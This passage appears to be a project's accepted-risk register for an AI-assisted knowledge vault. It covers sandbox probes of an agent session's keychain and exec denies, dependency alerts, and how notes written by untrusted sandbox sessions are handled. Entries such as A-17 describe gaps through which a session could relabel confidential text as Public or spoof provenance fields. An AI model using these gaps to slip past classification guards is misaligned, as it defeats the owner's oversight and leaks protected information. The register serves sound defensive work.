probes to the session that built this, and a refusal is not worked around.
`python3 <checkout>/tools/cos_sheet_session_probe.py --keychain-arm` proves
the keychain rules on THROWAWAY keychains, and fails closed (a crash or an
unrecognised result is a FAIL). Each row proves one rule:
`keychain-security` the exec deny; `keychain-file` and `keychain-library` the
`~/Library/Keychains` read deny; `keychain-library-mach` the Mach-service
denies alone, because its keychain sits outside every denied folder; and
`keychain-mach` each Mach-service deny directly. The two rows whose ONLY
barrier is a Mach deny also run under a matched control — the same profile
with the Mach denies taken out — and must SUCCEED there, so a refusal caused
by some other rule cannot read as a pass. And the keychain library counts as
refused only on one of four documented denial statuses from Apple's
`SecBase.h`, never on "it failed": a status meaning ABSENT, or one nobody has
documented, is a FAIL. `errSecInteractionRequired` (-25315) is deliberately
not one of them — it says the call NEEDS a prompt, which is a request rather
than a refusal. Until the plan lands,
`<checkout>` is the plan worktree,
`.plan-worktrees/the-sheet-talks-back-2026-09-18` under the repository root. The
model arms (a real token login, `--resume`, the Edit arm, the three Bash
rows, the token hidden from the session's commands) read `PEND` until the
owner stores a token. **Two of them were rebuilt on 2026-09-19** after
adversarial pass 4 found they could not fail: the Edit arm now exercises the
session's production tool list (`Edit`, not `Write`) against files it
pre-creates with a canary named for that run, and a target the model never
attempted FAILS instead of passing; the Bash rows are three, and the
granted-`Bash` control now runs under the exec-widened profile, where a shell
can actually start, so the control can succeed. Neither had ever run, because
no token was stored.
Until both have passed, item 4 rests partly on reasoning, and this entry says
so.

**What would reopen it:** the profile losing `(deny default)` or growing an
`(allow default)` — the self-test's `deny-by-default` row and a test both fail
on that, because no behavioural arm can see it; `Bash` reappearing on either
tool list; the exec allow widening past the folder holding the installed
`claude`; `tools/cos_sheet_session_probe.py` showing any
protected root accepting a write, or its `unix-socket:sandboxed` row reading
`connected`, or its `claude-tmp-base:other-session-scratchpad` row reading
`read` while `claude-tmp-base:own-scratch-still-reads` no longer does, or any
keychain row reading `LEAKED` or
`FOUND`, or any `launch-*` row failing (including a matched control that stops
answering — a control that refuses proves nothing), or the token visible to the
session's own commands, or the
self-test reporting `init-failure`
(Apple has marked `sandbox-exec` deprecated), or a Claude Code or macOS
upgrade that the probe was not re-run after. **Re-run the probe after every
such upgrade**; the allow-list is a measurement of one binary version: derived
on 2.1.275, whole probe re-passed on 2.1.276, and RE-DERIVED from the
violation log on **2.1.277** when the default flipped to deny. The launcher
carries that version as `MEASURED_CLAUDE_VERSION` and the sheet says so when
the running binary differs.

---

## A-16 · Python 3.10 keeps Pillow 12.3.0 and filelock 4.1.0

**Raised as:** open Dependabot alerts on the public repo, against `uv.lock`.
Counted on 2026-12-28: 46 open (1 critical, 4 high, 16 moderate, 25 low). This
entry covers 42 of them: 38 for filelock (fixes in 4.2.1, 4.2.12 or 4.3.0) and
4 for Pillow (3 fixed in 13.0.0, and alert 138 with no fixed version). The
other 4 are orjson; A-22 covers 3 of them. The first count,
on 2026-10-28, was 47.

**That count was too small.** The public database (OSV, read on 2026-12-29) lists
44 known faults for Pillow 12.3.0: 5 critical, 24 high, 15 moderate. 43 of them
are fixed in 13.0.0. For filelock 4.1.0 it lists 44: 1 high, 16 moderate, 27 low.

**Ruling:** the owner's, 2026-10-28: accept, rather than drop Python 3.10.
Renewed on 2026-12-28, until 2027-03-31:
- the filelock and Pillow faults on Python 3.10;
- Pillow alert 138, for every Python version.

Changed by the owner on 2026-12-29, after the new count: on Python 3.10 Brainiac
refuses pictures and PowerPoint files. The filelock faults stay accepted until
2027-03-31, with the count of 44.

**Why 3.10 cannot go.** `uv.lock` resolves Pillow 12.3.0 and filelock 4.1.0
ONLY under `python_full_version < '3.11'`; every 3.11+ install gets Pillow
13.0.0 and filelock 4.6.1. No fixed release supports 3.10. The Cowork VM runs
3.10: its Python is Cowork's, not ours, and its vendored wheels must be
cp310/abi3. Dropping 3.10 would leave the Cowork leg without an engine that
can run.

**What bounds it.**
- `ingest` is not in `cli.VM_ALLOWED`. But the host's Python imports the files
  that Cowork puts in the shared folder. On Python 3.10 the host does not give a
  picture from them to Pillow (`handlers.base.PYTHON_TOO_OLD_FOR_IMAGES`): pictures
  and PowerPoint files go to quarantine as `python_too_old_for_images`, and scanned
  PDF pages are not read. Pillow 12.3.0 stays installed there.
- On every Python version, pictures in an Excel file are not opened. Before
  2026-12-29, a picture on a sheet without cells was, with every Pillow decoder on.
- A library that Brainiac uses, `huggingface-hub`, calls filelock. Most of the
  filelock faults need another user, or write access to the lock folder. Some
  do not (alert 121).
- Pillow alert 138: a crafted image can crash the program through `ImageMath`.
  No use of `ImageMath` was found in our code (libraries not checked).

**What would reopen it:** 2027-03-31; Cowork moving its VM to Python 3.11+; a
fixed Pillow or filelock release for 3.10; a fixed release for alert 138; or
`ingest` (or any image parsing) joining `VM_ALLOWED`.

---

## A-17 · A sandbox draft keeps the classification it declares

**Raised as:** the 2026-11-04 health review. `draft_drain.sanitize_untrusted_note`
fixes the id, strips host-only provenance and stamps `provenance.trust:
untrusted`, but it does not look at `classification`, and the near-duplicate
tier guard (`brain.ingest.tierguard`, ENF-04) runs only in the ingest pipeline,
not in the drain (`grep -n "tierguard\|classification" src/brain/draft_drain.py`
returns nothing, checked 2026-11-04). So a draft from the Cowork sandbox, or
from the weekly synthesis sign-drain that shares the sanitizer, is signed at
whatever tier it declares. A session that read an MNPI note through the desk
can write the same text into a draft labelled `Public`.

**Ruling:** the owner's, 2026-11-04 — accept and record it, and build nothing.
Two fixes were offered and declined: running the ENF-04 tier guard on drained
drafts, and a minimum tier for every untrusted draft (the second would also
hide the owner's own correct sandbox notes, the same kind of demotion A-07
refused).

**Why the residual is small today.**
- A label only matters to a reader with a tier cap. The host CLI and the desk
  (`brain-mcp`) read the full vault by default (A-01). The capped reader is
  the VM's own `brain --role vm` CLI (`Internal`), and the leg that would write
  the low-labelled copy is the same leg, which already reads the full vault
  through the desk.
- A deployment that narrows the desk with `$BRAIN_MAX_EGRESS_TIER` is the case
  where a low label lets text through that the cap would have withheld.

**A second effect, smaller and easy to miss.** The generated egress ring
(`overlay/keywords-generated/`, SEC-07) harvests `project` notes classified
`Confidential` or above. A `project` note an untrusted lane writes at a lower
tier keeps its codename out of that ring, so the web-search guard does not
refuse it. The hand-written ring is unaffected.

**Not measured:** how many untrusted-authored notes now carry a tier lower
than the notes they quote. Nothing counts it.

**What would reopen it:** a deployment that narrows the desk with
`$BRAIN_MAX_EGRESS_TIER`, a new capped reader of the vault, or a measured
untrusted note that copies higher-tier text at a lower tier. The fix ready to
build is the first declined one: call the ENF-04 tier guard from the drain, so
a near-duplicate of a higher-tier note enters at that tier (raise only, never
lower).

---

## A-18 · python-pptx stays, with no upstream release since 2024-08-07

**Raised as:** the repo-health review of 2026-11-13 (DEPS-01). python-pptx 1.0.2
is the latest release; the repository's last push is the same day, 544 issues
are open, and it is not archived. About 138 million downloads a month show it
is still widely used.

**Ruling:** the owner's, 2026-11-13 — keep python-pptx and accept the risk,
rather than vendor it or replace it.

**Why the residual is small.** Only `src/brain/ingest/handlers/pptx.py` and
`concealment_office.py` use it, during ingest, and `ingest` is not in
`cli.VM_ALLOWED`. Only one vault holds `.pptx` files (141 of 2,800 originals).
The ingest tests for XML entity bombs and encrypted Office files pass on it.

**Not measured:** python-pptx's own security record. No advisory was checked
beyond the review date.

**What would reopen it:** a published security advisory against python-pptx
with no upstream fix, or the yearly advisory check (next due 2027-11-13)
finding one.

---

## A-19 · A result row says a note is our own output, from the note's own frontmatter

**Raised as:** the 2026-11-17 retrospective: an agent treated its own earlier
proposal as outside evidence because both came back as `type: source`,
`content_trust: untrusted-source`. `egress.apply_gate` now adds `own_output:
true` (and `produced_by` when the value is a known surface) to a surfaced note
row.

**Egress decision (hardening, 2026-11-17).** The two keys are emitted at every
tier the ROW passes, like `concealment` (M-3b): `ClassificationFilter` drops rows
and never strips fields, so this is a decision, not an accident. It is safe
because the value is a closed vocabulary (`true`, plus one of five fixed surface
names) about a row the caller may already see. It runs after the filter, so a
note withheld at retrieval is never looked up and leaks no id, mark or value.
A note whose indexed tier was raised after retrieval still passes today's
filter (out of scope); it gets NO mark, because the mark is applied only when
the index's tier equals the row's own.

**Signal.** `deliverable` true/"true"/"yes", or `provenance.produced_by` equal
to `inbox-deliverables` or `brainiac-codex-weekly-synthesis`. `promote`,
`save-conversation` and `kb-curator` stamp every note they write, decisions
included, so they never mark a note alone. This narrows the brief's "any
`provenance.produced_by`" rule on purpose.

**Residual risk.** `capture` keeps caller keys, so a captured OUTSIDE note can
claim `produced_by: inbox-deliverables`, or carry `deliverable: true`, and be
marked own output; both signals are spoofable. The mark then
tells the agent to distrust it as evidence, which is the safe direction, and it
cannot be used to raise trust: no field says "trusted". An unknown string is never
echoed. Frontmatter over 4096 characters is cut by the indexer and carries
`_truncated`; such a row carries no mark (absent is not an assurance).

**What would reopen it:** a mark used to RAISE trust anywhere, or a new
producing surface that should mark notes.

---

## A-20 · The broker refuses a drop-lane successor, and a declared pair is the same grant

**Decision (owner, 2026-11-24, security finding F53).** Anyone who can write the
`inbox/` drop folder (a Cowork session can) can drop a file whose text, links
and name relate it to a note it wants retired. The broker's `supersede` verb
therefore REFUSES every successor the drop lane signed (`dropzone_source`: an
`origin` under `raw/originals/`, or `provenance.produced_by` of
`inbox-deliverables`) and names the host command: `brain supersede <old> <new>
--reason ...`. Both fields are host-written at ingest, so the VM cannot forge or
strip them.

**What this costs.** The broker route no longer works for the owner's own
dropped file. The audit chain records 7 earlier broker supersessions by the owner
that took exactly that route; each now needs the host command. This is accepted:
nothing off the mount records who delivered a file into `inbox/`, so no check
inside the engine can tell the owner's file from a VM-dropped one.

**Residual risk.** The sidecar and `replaces:` routes already give a session the
same capability. They stage a default-reject owner question and never retire a
note alone (F12, F14); the transcript lane has no matching refusal. A session
that wants a note retired still reaches the owner's question card, not the
chain. The owner's host terminal keeps `brain supersede` and `brain unsupersede`.

**Considered and not built: a host-signed delivery receipt.** A receipt would let
a session supersede after the owner vouched for a file. It needs the owner at a
host terminal to create it, which is the same step as running `brain supersede`
once. It adds a signed store and a new verb for no new capability.

**What would reopen it:** a record, off the mount, of who delivered a file into
`inbox/`; or a second route that retires a note without the owner's answer.

---

## A-21 · A rebuilt import record does not know every file

**Decision (DATA-01, 2026-12-27; tightened 2026-12-28).** The import record connects the hash of each
imported original to its note, so a file that is dropped again keeps its level.
`.brain/ingest-manifest.json` is on the mount, where a Cowork session can change
it. The host keeps a private copy in the host index folder
(`import-record-*.json`), and for the same hash the private entry wins. When there is
no private copy and the shared record is missing or unreadable (a restore on a
new Mac: the backup leaves `.brain/` out), the host makes the record again once
from `raw/originals/` and the signed raw notes. It then tells the owner once how
many originals have no link.

Because an unlinked original can still sit in `raw/originals/` after a rebuild or
when an entry is lost from a complete or absent record, `waiting_floor` compares
each unknown file (on both the drop zone and the transcript route) against
`raw/originals/`. An identical file with no entry is imported at `MNPI`, with a
fixed reason sentence (no file name) in its drop-zone warning and signed audit
entry (transcripts record it in the signed audit entry only); unrelated files
keep their usual level.

**Residual risk and limits left.** An identical file whose entry was lost now
gets `MNPI` instead of its old lower-or-default level (including transcripts,
originals that shared a note, originals whose note changed after signing, and
re-imports after a rebuild). The limits that remain are:

- **Removed or changed original:** if the kept original in `raw/originals/` was
  removed or its bytes were changed, the compare cannot match it and the file
  gets the usual level;
- **Re-saved copy with other bytes:** a file re-saved with different bytes does
  not match the archived original's hash and gets the usual level;
- **Uncomparable archive entry or unreadable same-size original:** a linked
  folder, an unlistable folder, or a non-regular entry under `raw/originals/`
  raises every new file to `MNPI`, and an unreadable regular original raises
  same-size new files to `MNPI`. When the record is not waiting,
  `import_record_findings` emits one `import-record-blocked` banner naming only
  the count and `raw/originals/` (never entry names); while the record is
  waiting, `import-record-waiting` is shown instead and `import-record-blocked`
  is suppressed;
- **Per-file archive walk cost:** each new file walks `raw/originals/` under the
  hourly job's writer lock. Measured on a throwaway vault with 3,255 archived
  originals (2026-12-28, 3 runs each, 1-min load 13.0–20.4): a single import
  added 0.55 s median (1.27 s to 1.83 s), and a 100-file batch added 94.2 s
  median (114.1 s to 208.3 s), or 0.94 s per file.

**Safe-side `MNPI` cases.** On a same-day retry after a failed first write, the
compare passes over this claim's own archive path (`raw/originals/<today>-<stem>/<name>`)
only when neither `raw/<slug>.md` nor `raw/<slug>-<ext>.md` exists and a verified
audit log exists on disk with no completed write or delete for either candidate
id. For a second read of an empty scan (`EXTRACT_RETRY`), it passes over the one
original that the verified signed log connects to the manifest's note, so an
unsignedly modified scan note raises the retry to `MNPI`. These cases stay `MNPI`
on the safe side:

- a failed first write when the audit log is absent or cannot be verified;
- a retry on a later day;
- a second format (`memo.txt` beside a kept `memo.md`) whose first try failed;
- a failed `memo.txt` when a file of the same day named `memo-txt` already has
  the note that would be its second-format id;
- a second try after the note was written (it can raise that note);
- a refused file (`note_id_collision`) dropped again under another name;
- a returned file that got a numbered name (`memo.1.txt`) because another file
  took its name in the inbox;
- a lost entry of a ZIP or email file, which also raises its members.

Nothing about a transcript starts a wait: not a lost note, not a lost text and not a lost
recording. Its link cannot be made in any case. A note under `raw/` that began as a draft
does not start one either, and never gets a link: its `origin` is only what the draft says.

**An older import, and a file that replaced its original.** An older release signed the
name of the original, but no hash and no size. Two signed facts can still show the change,
and each of them starts a wait:

- a second import signed the same name. An import never replaces a file, so the first
  original was lost before;
- the original is a text file (`.txt`, `.md`, `.csv`) and its words are not those of its
  signed note. The note is a copy of these words, plus the links that Brainiac adds.

For another format (PDF, Word, web page), or when the note is lost or was changed, there is
no such evidence, and the file at the place is accepted. A later release can read these
formats differently, so other words in the note prove nothing. The time of the file proves
nothing: a restore can give each file a new time, and a vault that was restored in this way
would wait for ever. A known file is then imported as a new one only when all of this is true:

1. a release before this one imported it, and it is not a text file with an unchanged note;
2. there is no private copy, and the shared record is missing or not usable;
3. something other than Brainiac put another readable file at the place of the original;
4. the owner drops the file again.

Also then, the cross-tier guard compares its text with all the indexed notes and raises it to
the level of its old note. It does not compare a text below 1,024 bytes. Each import from this
release on signs the hash of its original, so the list of such files does not grow. Measured
on the reference vault on 2026-12-27: 2,879 older imports, no name signed twice, and all of
the 863 text files that have an unchanged note have the words of that note.

A shared record that was shortened, but still readable, before the first run is
copied as it is: nothing shows that links are missing. A link that a Cowork
session adds for an unknown hash is still accepted, and the next save copies it
to the private record. It can make a new file read as a duplicate; it cannot
change the entry of a known file.

**The rebuild completes only when it can account for each imported note.** "Cannot be
read" and "partly missing" never count as "absent". The signed log names the archived
original of each import and its sha256, so an original that is lost or replaced is seen
also when its note is lost too. A name alone is no proof when the log has a hash.
The rebuild waits, and tries again at each import, while one of these is true: the audit
log is missing, is not verified or does not know an imported note; an imported note that the
log names is missing; an original that a note or the log names is missing, cannot be read,
is shown not to be the imported one, or is a link; a note or a folder under `raw/`
cannot be read; or the shared record is there but cannot be read. Imports continue during the wait:

- when each original is proved to be in the archive, a new file is compared with all of
  them. The same bytes come back at `MNPI`, as a second note, or stay known when the
  link is proved. All other files get their usual level;
- when an original is not proved, a file cannot be compared, or the audit log cannot show
  that all originals are there, each new file can be a known one. All files get `MNPI`.

No run writes over a record. A save moves the old shared file first, and deletes it only
when the moved bytes are readable and each of their entries is in the new record. Else it
keeps that file beside the new one (`ingest-manifest.unusable-*`; for the private copy
`import-record-*.damaged`). While the rebuild waits, a shared record that only cannot be
read stays in its place.

**How the owner ends a wait.** Restore the audit log or `raw/` from the backup, or make the
files readable; the next import completes the record. The notes that were imported during the
wait do not prevent this, although a restored log does not know them.

When the evidence is lost for good, delete the private file that the alert names. This is also
the only end for an imported note that somebody moved out of `raw/` without a signed delete.
The next import then accepts the shared record as it is (when that file is the one that cannot
be read, move it away first, and the rebuild runs without it); an identical file without a link
in it still gets `MNPI` via the `raw/originals/` compare, while a file whose kept original was
removed or changed is imported as a new file. A private copy that is there but cannot be read
stops the import with an error that names the file: make it readable, or delete it.

**What would reopen it:** a signed field that names the archived text of a
transcript, or a backup that includes the import record.

---

## A-22 · orjson 3.13.0 stays in the lock file, for a test tool only

**Raised as:** three open Dependabot alerts on the public repo, against
`uv.lock`: 137 (critical, GHSA-x24x-6cph-g679), 136 (high, GHSA-8w9h-qcf8-jg86)
and 134 (high, GHSA-gxwc-9pfr-x84p).

**Ruling:** the owner's, 2026-12-29: accept these three alerts until 2027-03-31.
An older text of A-16 named a ruling of 2026-12-25; no record of it was found in
this repo, so this entry is the ruling.

**Why it cannot be repaired now.** 3.13.0 is the newest release, and no advisory
names a fixed version (both checked on 2026-12-29).

**What bounds it.** In `uv.lock` only `ranx` needs orjson, and only the optional
`eval` extra needs `ranx`. `requirements.lock` has neither, so an installed copy
does not get orjson. One file imports `ranx` (`eval/harness.py`, the search
quality test), and no file imports orjson.
`packaging/dependency-manifest.json` and `packaging/sbom.cdx.json` also name
orjson (3.11.9): they record the build environment, not an installation.

**Not covered:** alert 135 (medium, GHSA-xx49-6mph-j9xm), also orjson with no
fixed version. The owner was not asked about it.

**What would reopen it:** 2027-03-31; a fixed orjson release; orjson in
`requirements.lock`; or an import of orjson or `ranx` in `src/`.

---

## Not accepted, and deliberately absent

The synthesis sign-drain finding ("Synthesis sign-drain signs untrusted
LLM-written notes", critical, `c9ba28c`) is **not** here. It was a real gap and
it is fixed: `brain write --untrusted-author` now applies the audited draft
path's controls before signing, and `draft_drain.sanitize_untrusted_note` is the
single implementation both paths call.
